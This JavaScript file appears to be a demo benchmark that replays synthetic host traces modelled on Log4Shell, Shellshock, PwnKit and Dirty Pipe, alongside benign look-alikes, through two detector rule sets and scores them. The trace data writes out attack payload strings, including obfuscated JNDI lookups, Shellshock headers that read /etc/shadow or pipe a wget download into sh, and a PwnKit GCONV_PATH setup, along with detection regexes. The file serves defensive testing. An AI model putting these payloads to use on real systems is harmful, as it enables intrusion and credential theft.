/* Detection replay benchmark (demo). Recorded host traces shaped like public reproductions of four well-known CVEs,
   mixed with benign workloads that look similar. Each trace has an expected verdict, the moment the exploit starts
   and the moment it does damage. A small rule engine replays every trace event by event for two detector releases;
   a scorer reports detections, false alarms, time to verdict and whether the verdict came before the damage.
   Traces, hosts and addresses are synthetic (RFC 5737 documentation ranges, .example hosts). By Kanishk Thakar. MIT licence. */
(function () {
  "use strict";
  const esc = (s) => String(s).replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
  function rng(seed) { let s = seed >>> 0; return () => { s = (s + 0x6d2b79f5) >>> 0; let t = s; t = Math.imul(t ^ (t >>> 15), t | 1); t ^= t + Math.imul(t ^ (t >>> 7), t | 61); return ((t ^ (t >>> 14)) >>> 0) / 4294967296; }; }
  const ALLOW = ["artifacts.build.example", "ldap.corp.example", "dns.corp.example", "updates.corp.example"];

  // ---- scripted events per trace (t in ms from the start of the exploit or workload) ----
  const X = (t, kind, f) => ({ t, kind, ...f });
  const log4 = (payload, cb, extra) => [
    X(0, "log", { proc: "java", pid: 410, msg: `GET /search?q=${payload} 200`, start: 1 }),
    ...extra,
  ];
  const TRACES = [
    { id: "L1", cls: "CVE-2021-44228 (Log4Shell)", truth: "malicious", note: "Plain JNDI lookup in a request logged by a Java service.",
      ev: log4("${jndi:ldap://198.51.100.7:1389/a}", 0, [X(180, "net", { proc: "java", pid: 410, dst: "198.51.100.7", port: 1389 }), X(420, "file", { proc: "java", pid: 410, path: "/tmp/.k", mode: "w", impact: 1 }), X(900, "exec", { proc: "sh", pid: 433, parent: "java", ppid: 410, uid: 1001, argv: ["-c", "/tmp/.k"] })]) },
    { id: "L2", cls: "CVE-2021-44228 (Log4Shell)", truth: "malicious", note: "Same exploit with the lookup keyword split by nested ${lower:} lookups.",
      ev: log4("${${lower:j}ndi:${lower:l}dap://203.0.113.40/x}", 0, [X(240, "net", { proc: "java", pid: 410, dst: "203.0.113.40", port: 389 }), X(510, "file", { proc: "java", pid: 410, path: "/tmp/.x", mode: "w", impact: 1 }), X(1100, "exec", { proc: "sh", pid: 441, parent: "java", ppid: 410, uid: 1001, argv: ["-c", "/tmp/.x"] })]) },
    { id: "L3", cls: "CVE-2021-44228 (Log4Shell)", truth: "malicious", note: "Plain lookup, but the callback to the attacker's LDAP server only comes 3.4 s later.",
      ev: log4("${jndi:ldap://198.51.100.23/z}", 0, [X(3400, "net", { proc: "java", pid: 410, dst: "198.51.100.23", port: 389 }), X(3700, "file", { proc: "java", pid: 410, path: "/tmp/.z", mode: "w", impact: 1 }), X(3900, "exec", { proc: "sh", pid: 452, parent: "java", ppid: 410, uid: 1001, argv: ["-c", "/tmp/.z"] })]) },
    { id: "S1", cls: "CVE-2014-6271 (Shellshock)", truth: "malicious", note: "Function definition with a trailing command in the User-Agent header of a CGI request.",
      ev: [X(0, "log", { proc: "httpd", pid: 220, msg: "GET /cgi-bin/status 200 ua=\"() { :; }; /bin/cat /etc/shadow\"", start: 1 }), X(40, "exec", { proc: "bash", pid: 231, parent: "httpd", ppid: 220, uid: 48, argv: ["/var/www/cgi-bin/status"], env: { HTTP_USER_AGENT: "() { :; }; /bin/cat /etc/shadow" } }), X(46, "file", { proc: "cat", pid: 232, path: "/etc/shadow", mode: "r", impact: 1 })] },
    { id: "S2", cls: "CVE-2014-6271 (Shellshock)", truth: "malicious", note: "Same pattern in a Cookie header, followed by a download.",
      ev: [X(0, "log", { proc: "httpd", pid: 220, msg: "GET /cgi-bin/menu 200", start: 1 }), X(35, "exec", { proc: "bash", pid: 236, parent: "httpd", ppid: 220, uid: 48, argv: ["/var/www/cgi-bin/menu"], env: { HTTP_COOKIE: "() { _; } >_[$($())] { wget -qO- http://203.0.113.9/s | sh; }" } }), X(70, "net", { proc: "wget", pid: 237, dst: "203.0.113.9", port: 80, impact: 1 })] },
    { id: "P1", cls: "CVE-2021-4034 (PwnKit)", truth: "malicious", note: "pkexec started with an empty argument list and a crafted GCONV_PATH.",
      ev: [X(0, "exec", { proc: "pwn", pid: 801, parent: "bash", ppid: 780, uid: 1004, argv: [], start: 1 }), X(30, "exec", { proc: "pkexec", pid: 802, parent: "pwn", ppid: 801, uid: 1004, argv: [], env: { GCONV_PATH: "." } }), X(60, "exec", { proc: "sh", pid: 802, parent: "pkexec", ppid: 801, uid: 0, argv: [], impact: 1 })] },
    { id: "P2", cls: "CVE-2021-4034 (PwnKit)", truth: "malicious", note: "Same exploit from a service account, payload renamed.",
      ev: [X(0, "exec", { proc: "updater", pid: 905, parent: "cron", ppid: 1, uid: 998, argv: [], start: 1 }), X(22, "exec", { proc: "pkexec", pid: 906, parent: "updater", ppid: 905, uid: 998, argv: [], env: { GCONV_PATH: "." } }), X(55, "exec", { proc: "sh", pid: 906, parent: "pkexec", ppid: 905, uid: 0, argv: [], impact: 1 })] },
    { id: "D1", cls: "CVE-2022-0847 (Dirty Pipe)", truth: "malicious", note: "Splices attacker bytes into the page cache of read-only /etc/passwd.",
      ev: [X(0, "exec", { proc: "dp", pid: 611, parent: "bash", ppid: 600, uid: 1002, argv: ["/etc/passwd"], start: 1 }), X(5, "open", { proc: "dp", pid: 611, path: "/etc/passwd", mode: "r" }), X(12, "splice", { proc: "dp", pid: 611, path: "/etc/passwd", fdMode: "r", uid: 1002 }), X(140, "exec", { proc: "su", pid: 615, parent: "bash", ppid: 600, uid: 0, argv: [], impact: 1 })] },
    { id: "D2", cls: "CVE-2022-0847 (Dirty Pipe)", truth: "malicious", note: "Same technique against the setuid binary /usr/bin/su instead of /etc/passwd.",
      ev: [X(0, "exec", { proc: "dp2", pid: 620, parent: "bash", ppid: 600, uid: 1002, argv: ["/usr/bin/su"], start: 1 }), X(5, "open", { proc: "dp2", pid: 620, path: "/usr/bin/su", mode: "r" }), X(11, "splice", { proc: "dp2", pid: 620, path: "/usr/bin/su", fdMode: "r", uid: 1002 }), X(200, "exec", { proc: "su", pid: 624, parent: "bash", ppid: 600, uid: 0, argv: [], impact: 1 })] },
    { id: "B1", cls: "Benign: build server", truth: "benign", note: "A Java CI agent runs a build: it starts shells, compiles and downloads from the artifact store.",
      ev: [X(0, "log", { proc: "java", pid: 300, msg: "Started build #4411 for main", start: 1 }), X(60, "exec", { proc: "sh", pid: 311, parent: "java", ppid: 300, uid: 1100, argv: ["-c", "make test"] }), X(240, "exec", { proc: "gcc", pid: 312, parent: "sh", ppid: 311, uid: 1100, argv: ["-O2", "-c", "parser.c"] }), X(900, "net", { proc: "curl", pid: 318, dst: "artifacts.build.example", port: 443 }), X(1300, "file", { proc: "sh", pid: 311, path: "/tmp/build-4411/out.tar", mode: "w" })] },
    { id: "B2", cls: "Benign: WAF self-test", truth: "benign", note: "A scanner request with a JNDI string is logged and blocked; no outbound connection follows.",
      ev: [X(0, "log", { proc: "java", pid: 410, msg: "WAF blocked GET /?q=${jndi:ldap://scanner.example/t} 403", start: 1 }), X(300, "log", { proc: "java", pid: 410, msg: "GET /health 200" })] },
    { id: "B3", cls: "Benign: admin uses pkexec", truth: "benign", note: "An administrator restarts a service through pkexec with normal arguments.",
      ev: [X(0, "exec", { proc: "pkexec", pid: 702, parent: "bash", ppid: 700, uid: 1000, argv: ["systemctl", "restart", "nginx"], start: 1 }), X(80, "exec", { proc: "systemctl", pid: 702, parent: "pkexec", ppid: 700, uid: 0, argv: ["restart", "nginx"] })] },
    { id: "B4", cls: "Benign: CGI health check", truth: "benign", note: "A probe calls the same CGI script with ordinary headers.",
      ev: [X(0, "log", { proc: "httpd", pid: 220, msg: "GET /cgi-bin/status 200 ua=\"healthcheck/2.1\"", start: 1 }), X(38, "exec", { proc: "bash", pid: 239, parent: "httpd", ppid: 220, uid: 48, argv: ["/var/www/cgi-bin/status"], env: { HTTP_USER_AGENT: "healthcheck/2.1" } })] },
    { id: "B5", cls: "Benign: backup with splice", truth: "benign", note: "A backup daemon uses splice() into a file it opened for writing.",
      ev: [X(0, "open", { proc: "backupd", pid: 520, path: "/var/backups/db.bin", mode: "rw", start: 1 }), X(9, "splice", { proc: "backupd", pid: 520, path: "/var/backups/db.bin", fdMode: "rw", uid: 0 })] },
    { id: "B6", cls: "Benign: LDAP login", truth: "benign", note: "A Java app logs a templated line, then queries the corporate directory.",
      ev: [X(0, "log", { proc: "java", pid: 410, msg: "login template user=${uid} realm=corp", start: 1 }), X(150, "net", { proc: "java", pid: 410, dst: "ldap.corp.example", port: 389 })] },
    { id: "B7", cls: "Benign: package upgrade", truth: "benign", note: "The package manager replaces /usr/bin/su as root.",
      ev: [X(0, "exec", { proc: "dpkg", pid: 990, parent: "apt", ppid: 989, uid: 0, argv: ["--unpack", "login.deb"], start: 1 }), X(400, "file", { proc: "dpkg", pid: 990, path: "/usr/bin/su", mode: "w", uid: 0 })] },
    { id: "B8", cls: "Benign: exported shell function", truth: "benign", note: "A developer's shell passes an exported function to a child bash, with no trailing command.",
      ev: [X(0, "exec", { proc: "bash", pid: 1210, parent: "bash", ppid: 1200, uid: 1000, argv: ["./deploy.sh"], env: { "BASH_FUNC_greet%%": "() {  echo hello\n}" }, start: 1 })] },
  ];
  // Background noise from the same hosts, interleaved at seeded times. None of it should trigger a rule.
  const NOISE = [
    (r) => ({ kind: "exec", proc: "logrotate", pid: 50 + Math.floor(r() * 40), parent: "cron", ppid: 1, uid: 0, argv: ["/etc/logrotate.conf"] }),
    (r) => ({ kind: "net", proc: "systemd-resolved", pid: 90, dst: "dns.corp.example", port: 53 }),
    (r) => ({ kind: "log", proc: "sshd", pid: 120, msg: `Accepted publickey for deploy from 192.0.2.${10 + Math.floor(r() * 50)}` }),
    (r) => ({ kind: "file", proc: "node_exporter", pid: 140, path: "/proc/stat", mode: "r" }),
    (r) => ({ kind: "net", proc: "apt", pid: 160, dst: "updates.corp.example", port: 443 }),
    (r) => ({ kind: "log", proc: "nginx", pid: 180, msg: `GET /static/app.${Math.floor(r() * 900 + 100)}.js 200` }),
  ];
  function build() {
    return TRACES.map((tr, k) => {
      const r = rng(9100 + k), lead = 2000 + Math.floor(r() * 3000), span = tr.ev[tr.ev.length - 1].t + 1500;
      const ev = tr.ev.map((e) => ({ ...e, t: e.t + lead }));
      const n = 18 + Math.floor(r() * 14);
      for (let i = 0; i < n; i++) ev.push({ t: Math.floor(r() * (lead + span)), noise: 1, ...NOISE[Math.floor(r() * NOISE.length)](r) });
      ev.sort((a, b) => a.t - b.t);
      const t0 = ev.find((e) => e.start).t, imp = ev.find((e) => e.impact);
      return { ...tr, ev, t0, impactAt: imp ? imp.t : null };
    });
  }

  // ---- detector releases: which rule variants are switched on ----
  const RULES = {
    jndi_string: "Log line contains ${jndi:",
    jndi_callback: "Log line with ${ then, within 2 s, the same process connects to a host not on the allowlist",
    java_shell: "A Java process starts a shell",
    pkexec_nonroot: "pkexec run by a non-root user",
    pkexec_argc0: "pkexec started with an empty argument list",
    shellshock_loose: "Environment value starting with () {",
    shellshock_strict: "Environment value with a function definition followed by more text",
    passwd_write: "Non-root write or splice into /etc/passwd",
    splice_ro: "splice() into a file opened read-only",
  };
  const RELEASES = {
    "Detector v1": ["jndi_string", "pkexec_nonroot", "shellshock_loose", "passwd_write"],
    "Detector v2": ["jndi_callback", "java_shell", "pkexec_argc0", "shellshock_strict", "passwd_write", "splice_ro"],
  };
  const shells = ["sh", "bash", "dash"];
  const envVals = (e) => Object.values(e.env || {});
  // Replays one trace through the enabled rules and returns the first alert (or none).
  function replay(trace, on) {
    const has = (k) => on.includes(k); const pending = []; // log lines with ${ waiting for a callback
    for (const e of trace.ev) {
      const hit = (rule) => ({ verdict: "malicious", at_ms: e.t, rule });
      if (e.kind === "log") {
        if (has("jndi_string") && /\$\{jndi:/i.test(e.msg)) return hit("jndi_string");
        if (has("jndi_callback") && e.msg.includes("${")) pending.push({ pid: e.pid, t: e.t });
      }
      if (e.kind === "net" && has("jndi_callback") && !ALLOW.includes(e.dst) && pending.some((p) => p.pid === e.pid && e.t - p.t <= 2000)) return hit("jndi_callback");
      if (e.kind === "exec") {
        if (has("java_shell") && e.parent === "java" && shells.includes(e.proc)) return hit("java_shell");
        if (e.proc === "pkexec" && has("pkexec_nonroot") && e.uid !== 0) return hit("pkexec_nonroot");
        if (e.proc === "pkexec" && has("pkexec_argc0") && e.argv.length === 0) return hit("pkexec_argc0");
        if (has("shellshock_loose") && envVals(e).some((v) => /^\(\)\s*\{/.test(v))) return hit("shellshock_loose");
        if (has("shellshock_strict") && envVals(e).some((v) => /^\(\)\s*\{[^}]*\}\s*\S/.test(v))) return hit("shellshock_strict");
      }
      if (e.kind === "splice" || (e.kind === "file" && e.mode === "w")) {
        if (has("passwd_write") && e.path === "/etc/passwd" && e.uid !== 0) return hit("passwd_write");
        if (has("splice_ro") && e.kind === "splice" && e.fdMode === "r") return hit("splice_ro");
      }
    }
    return { verdict: "benign" };
  }
  const runRelease = (traces, name) => Object.fromEntries(traces.map((t) => [t.id, replay(t, RELEASES[name])]));

  // ---- scorer: works on any verdict JSON {traceId: {verdict, at_ms}} ----
  const median = (a) => { if (!a.length) return null; const s = a.slice().sort((x, y) => x - y), m = s.length >> 1; return s.length % 2 ? s[m] : (s[m - 1] + s[m]) / 2; };
  function score(traces, out) {
    const rows = traces.map((t) => {
      const o = out[t.id] || {}; const said = String(o.verdict || "").toLowerCase() === "malicious" ? "malicious" : "benign";
      const at = Number(o.at_ms); const ttv = t.truth === "malicious" && said === "malicious" && isFinite(at) ? at - t.t0 : null;
      const before = ttv !== null && t.impactAt !== null ? at < t.impactAt : null;
      const res = t.truth === "malicious" ? (said === "malicious" ? "detected" : "missed") : (said === "malicious" ? "false alarm" : "quiet");
      return { t, said, ttv, before, res, rule: o.rule || "" };
    });
    const mal = rows.filter((r) => r.t.truth === "malicious"), ben = rows.filter((r) => r.t.truth === "benign");
    const ttvs = mal.map((r) => r.ttv).filter((x) => x !== null);
    return { rows, det: mal.filter((r) => r.res === "detected").length, nMal: mal.length, fa: ben.filter((r) => r.res === "false alarm").length, nBen: ben.length,
      med: median(ttvs), max: ttvs.length ? Math.max(...ttvs) : null, before: mal.filter((r) => r.before).length };
  }

  let TR = null;
  const pill = (res) => `<span class="pill ${res === "detected" || res === "quiet" ? "good" : "bad"}">${res}</span>`;
  const ms = (x) => (x === null ? "" : x >= 1000 ? (x / 1000).toFixed(1) + " s" : x + " ms");
  function render() {
    let out; const msg = document.getElementById("pl-msg");
    try { out = JSON.parse(document.getElementById("pl-ta").value); msg.textContent = ""; } catch (e) { msg.innerHTML = `<span class="err">Not valid JSON: ${esc(e.message)}</span>`; return; }
    const s = score(TR, out), base = score(TR, runRelease(TR, "Detector v1"));
    const classes = [...new Set(TR.filter((t) => t.truth === "malicious").map((t) => t.cls))];
    document.getElementById("pl-out").innerHTML = `
      <div class="grid3">
        <div class="card"><div class="label">Exploits detected</div><div class="stat">${s.det}/${s.nMal}</div><div class="note">${s.before} of them before the damage event.</div></div>
        <div class="card"><div class="label">False alarms on benign look-alikes</div><div class="stat" style="color:${s.fa ? "var(--bad)" : "var(--good)"}">${s.fa}/${s.nBen}</div></div>
        <div class="card"><div class="label">Time to verdict</div><div class="stat">${s.med === null ? "n/a" : ms(s.med)} <small>median</small></div><div class="note">Slowest: ${s.max === null ? "n/a" : ms(s.max)}. Measured from the first exploit event.</div></div>
      </div>
      <div class="tablewrap" style="margin-top:14px"><table><tr><th>Exploit class</th><th>Detected</th><th>Median time to verdict</th></tr>${classes.map((c) => { const rs = s.rows.filter((r) => r.t.cls === c); const tt = rs.map((r) => r.ttv).filter((x) => x !== null); return `<tr><td>${esc(c)}</td><td class="mono">${rs.filter((r) => r.res === "detected").length}/${rs.length}</td><td class="mono">${tt.length ? ms(median(tt)) : "n/a"}</td></tr>`; }).join("")}</table></div>
      <div class="tablewrap" style="margin-top:14px"><table><tr><th>Trace</th><th>Expected</th><th>Result</th><th>Rule</th><th>Time to verdict</th><th>Before damage?</th><th>vs Detector v1</th></tr>${s.rows.map((r, i) => { const b = base.rows[i]; const ch = r.res === b.res ? (r.ttv !== null && b.ttv !== null && r.ttv !== b.ttv ? (r.ttv > b.ttv ? '<span class="pill warn">slower</span>' : '<span class="pill good">faster</span>') : "") : (r.res === "detected" || r.res === "quiet" ? '<span class="pill good">fixed</span>' : '<span class="pill bad">newly broken</span>');
        return `<tr><td><b>${r.t.id}</b> <span class="note">${esc(r.t.cls)}</span></td><td>${r.t.truth}</td><td>${pill(r.res)}</td><td class="small mono">${esc(r.rule)}</td><td class="mono">${ms(r.ttv)}</td><td>${r.before === null ? "" : r.before ? "yes" : '<span class="pill bad">no</span>'}</td><td>${ch}</td></tr>`; }).join("")}</table></div>`;
  }
  function showTrace() {
    const t = TR.find((x) => x.id === document.getElementById("pl-trace").value) || TR[0];
    const al = Object.fromEntries(Object.keys(RELEASES).map((n) => [n, replay(t, RELEASES[n])]));
    const detail = (e) => e.kind === "exec" ? `${e.parent} → ${e.proc} ${JSON.stringify(e.argv)} uid=${e.uid}${e.env ? " env " + JSON.stringify(e.env) : ""}` : e.kind === "log" ? e.msg : e.kind === "net" ? `${e.proc} → ${e.dst}:${e.port}` : `${e.proc} ${e.kind} ${e.path} (${e.mode || "fd " + e.fdMode})`;
    document.getElementById("pl-view").innerHTML = `<p class="small">${esc(t.note)} Expected verdict: <b>${t.truth}</b>. ${Object.entries(al).map(([n, a]) => `${n}: ${a.verdict === "malicious" ? `alert at ${a.at_ms} ms (${a.rule})` : "no alert"}`).join(" · ")}</p>
      <div class="tablewrap" style="max-height:320px;overflow:auto"><table><tr><th>t (ms)</th><th>Kind</th><th>Event</th><th></th></tr>${t.ev.map((e) => `<tr${e.noise ? ' style="opacity:.55"' : ""}><td class="mono">${e.t}</td><td>${e.kind}</td><td class="small mono" style="word-break:break-all">${esc(detail(e))}</td><td>${e.start ? '<span class="pill info">start</span> ' : ""}${e.impact ? '<span class="pill warn">damage</span> ' : ""}${Object.entries(al).filter(([, a]) => a.at_ms === e.t).map(([n]) => `<span class="pill bad">${n.replace("Detector ", "")} alerts</span>`).join(" ")}</td></tr>`).join("")}</table></div>`;
  }
  window.addEventListener("DOMContentLoaded", () => {
    TR = build();
    document.getElementById("pl-rules").innerHTML = `<div class="tablewrap"><table><tr><th>Rule</th><th>What it matches</th>${Object.keys(RELEASES).map((n) => `<th>${n}</th>`).join("")}</tr>${Object.entries(RULES).map(([k, v]) => `<tr><td class="mono small">${k}</td><td class="small">${esc(v)}</td>${Object.values(RELEASES).map((on) => `<td>${on.includes(k) ? "on" : ""}</td>`).join("")}</tr>`).join("")}</table></div>`;
    const sel = document.getElementById("pl-rel"); const names = Object.keys(RELEASES);
    sel.innerHTML = names.map((n) => `<option value="${n}">${n}</option>`).join("") + '<option value="own">Paste my own verdicts</option>'; sel.value = names[1];
    const load = () => { const v = sel.value; document.getElementById("pl-ta").value = JSON.stringify(v === "own" ? Object.fromEntries(TR.map((t) => [t.id, { verdict: "benign", at_ms: null }])) : runRelease(TR, v), null, 1); render(); };
    sel.onchange = load;
    const ts = document.getElementById("pl-trace"); ts.innerHTML = TR.map((t) => `<option value="${t.id}">${t.id}: ${esc(t.cls)}</option>`).join(""); ts.value = TR[0].id; ts.onchange = showTrace;
    document.getElementById("pl-go").onclick = render;
    load(); showTrace();
  });
})();
